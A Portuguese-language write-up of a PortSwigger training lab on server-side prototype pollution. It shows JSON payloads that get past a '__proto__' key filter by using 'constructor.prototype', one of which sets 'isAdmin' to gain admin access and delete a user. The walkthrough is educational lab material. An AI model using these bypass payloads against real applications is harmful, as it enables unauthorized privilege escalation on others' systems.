# Lab 08 — Bypassing Flawed Input Filters for Server-Side Prototype Pollution

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/prototype-pollution/server-side/lab-server-side-prototype-pollution-bypass-filters  
**Categoria:** Prototype Pollution

## Objetivo
Bypassar filtros de servidor que bloqueiam a chave `__proto__` usando o caminho alternativo `constructor.prototype`, depois escalar privilégios e deletar `carlos`.

## Vulnerabilidade
O servidor bloqueia explicitamente a chave `__proto__` nos JSONs recebidos (através de verificação de string), mas não bloqueia o acesso equivalente via `constructor.prototype`. Ambos os caminhos levam ao mesmo `Object.prototype`, mas apenas o primeiro é filtrado, deixando o segundo completamente aberto para exploração.

## Passos para resolver
1. Faça login com `wiener:peter` e capture `POST /my-account/change-address`.
2. Confirme que `__proto__` é bloqueado:
   ```json
   {
     "__proto__": {
       "json spaces": 10
     }
   }
   ```
   A indentação NÃO muda — o filtro está ativo.
3. Teste com `constructor.prototype` para confirmar o bypass:
   ```json
   {
     "constructor": {
       "prototype": {
         "json spaces": 10
       }
     }
   }
   ```
   A resposta JSON exibe indentação aumentada — prototype pollution confirmada.
4. Envie o payload de escalada de privilégios.
5. Recarregue a página, acesse o painel admin e delete `carlos`.

## Payload / Script

**Confirmação de bypass:**
```json
{
  "constructor": {
    "prototype": {
      "json spaces": 10
    }
  }
}
```

**Escalada de privilégios:**
```json
{
  "address_line_1": "Wiener HQ",
  "constructor": {
    "prototype": {
      "isAdmin": true
    }
  }
}
```

## Por que funciona
Em JavaScript, `obj.constructor` retorna a função construtora do objeto (ex: `Object`). `obj.constructor.prototype` é idêntico a `Object.prototype`. O filtro do servidor verifica literalmente a string `__proto__` nas chaves do JSON, mas não verifica `constructor` ou `prototype` individualmente. A função de mesclagem recursiva processa `constructor.prototype` como um objeto aninhado legítimo, mas ao fazer `target['constructor']['prototype']['isAdmin'] = true`, ela efetivamente escreve em `Object.prototype.isAdmin`, poluindo o protótipo de forma idêntica ao vetor `__proto__` bloqueado.
